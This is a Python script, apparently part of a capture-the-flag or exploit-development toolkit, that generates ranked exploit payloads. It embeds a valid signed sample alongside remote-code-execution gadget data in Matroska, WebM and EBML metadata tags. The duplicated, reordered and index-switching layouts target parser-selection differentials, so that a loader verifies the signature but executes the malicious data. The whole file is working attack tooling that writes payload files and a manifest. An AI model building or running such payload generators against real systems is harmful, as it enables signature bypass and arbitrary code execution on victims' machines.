#!/usr/bin/env python3
"""Build a compact queue for EBML/Matroska/WebM metadata parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-ebml-metadata-payloads"

EID_EBML = bytes.fromhex("1A45DFA3")
EID_EBML_VERSION = bytes.fromhex("4286")
EID_EBML_READ_VERSION = bytes.fromhex("42F7")
EID_EBML_MAX_ID_LENGTH = bytes.fromhex("42F2")
EID_EBML_MAX_SIZE_LENGTH = bytes.fromhex("42F3")
EID_DOC_TYPE = bytes.fromhex("4282")
EID_DOC_TYPE_VERSION = bytes.fromhex("4287")
EID_SEGMENT = bytes.fromhex("18538067")
EID_INFO = bytes.fromhex("1549A966")
EID_TITLE = bytes.fromhex("7BA9")
EID_MUXING_APP = bytes.fromhex("4D80")
EID_WRITING_APP = bytes.fromhex("5741")
EID_TAGS = bytes.fromhex("1254C367")
EID_TAG = bytes.fromhex("7373")
EID_TARGETS = bytes.fromhex("63C0")
EID_SIMPLE_TAG = bytes.fromhex("67C8")
EID_TAG_NAME = bytes.fromhex("45A3")
EID_TAG_STRING = bytes.fromhex("4487")
EID_TAG_LANGUAGE = bytes.fromhex("447A")


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def ebml_size(size: int) -> bytes:
    for width in range(1, 9):
        max_value = (1 << (7 * width)) - 2
        if size <= max_value:
            return ((1 << (7 * width)) | size).to_bytes(width, "big")
    raise ValueError(f"EBML element too large: {size}")


def ebml_uint(value: int) -> bytes:
    if value == 0:
        return b"\x00"
    return value.to_bytes((value.bit_length() + 7) // 8, "big")


def elem(eid: bytes, data: bytes) -> bytes:
    return eid + ebml_size(len(data)) + data


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown EBML metadata value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def simple_tag(name: str, value: bytes, value_mode: str, children: bytes = b"") -> bytes:
    body = (
        elem(EID_TAG_NAME, name.encode("ascii"))
        + elem(EID_TAG_LANGUAGE, b"und")
        + elem(EID_TAG_STRING, field_value(name, value, value_mode))
        + children
    )
    return elem(EID_SIMPLE_TAG, body)


def flat_tag_group(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    body = elem(EID_TARGETS, b"")
    body += b"".join(simple_tag(name, value, value_mode) for name, value in fields)
    return elem(EID_TAG, body)


def nested_tag_group(index: int, fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    children = b"".join(simple_tag(name, value, value_mode) for name, value in fields)
    parent = simple_tag(f"Group{index}", fields_text(fields, value_mode), value_mode, children)
    return elem(EID_TAG, elem(EID_TARGETS, b"") + parent)


def info_group(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    text = fields_text(fields, value_mode)
    body = elem(EID_TITLE, text)
    if fields:
        body += elem(EID_MUXING_APP, field_value(fields[0][0], fields[0][1], value_mode))
    if len(fields) > 1:
        body += elem(EID_WRITING_APP, field_value(fields[-1][0], fields[-1][1], value_mode))
    return elem(EID_INFO, body)


def ebml_header(doc_type: str) -> bytes:
    body = (
        elem(EID_EBML_VERSION, ebml_uint(1))
        + elem(EID_EBML_READ_VERSION, ebml_uint(1))
        + elem(EID_EBML_MAX_ID_LENGTH, ebml_uint(4))
        + elem(EID_EBML_MAX_SIZE_LENGTH, ebml_uint(8))
        + elem(EID_DOC_TYPE, doc_type.encode("ascii"))
        + elem(EID_DOC_TYPE_VERSION, ebml_uint(4))
    )
    return elem(EID_EBML, body)


def make_ebml(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    doc_type = "webm" if container_kind == "webm_tags" else "matroska"
    if container_kind in {"matroska_tags", "webm_tags"}:
        segment_body = elem(EID_TAGS, b"".join(flat_tag_group(group, value_mode) for group in groups))
    elif container_kind == "nested_simpletags":
        segment_body = elem(EID_TAGS, b"".join(nested_tag_group(idx, group, value_mode) for idx, group in enumerate(groups)))
    elif container_kind == "repeated_info":
        segment_body = b"".join(info_group(group, value_mode) for group in groups)
    elif container_kind == "mixed_info_tags":
        first = groups[:1]
        rest = groups[1:] or groups[:1]
        segment_body = b"".join(info_group(group, value_mode) for group in first)
        segment_body += elem(EID_TAGS, b"".join(flat_tag_group(group, value_mode) for group in rest))
    else:
        raise ValueError(f"unknown EBML container kind {container_kind}")
    return ebml_header(doc_type) + elem(EID_SEGMENT, segment_body)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"matroska_tags", "webm_tags", "nested_simpletags"}:
        value += 20
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_ebml(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["matroska_tags", "webm_tags", "nested_simpletags", "repeated_info", "mixed_info_tags"]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "ebml_valid_then_rce_groups", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "ebml_rce_then_valid_groups", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "ebml_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "ebml_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest), ("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "ebml_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest), (payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "ebml_full_inner_valid_then_rce_groups", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "ebml_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "ebml_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner), ("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "ebml_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner), ("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_ebml_meta_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_ebml_metadata",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in EBML/Matroska/WebM metadata to target container parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_ebml_metadata_rank"] = idx
        rec["inner_ebml_metadata_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
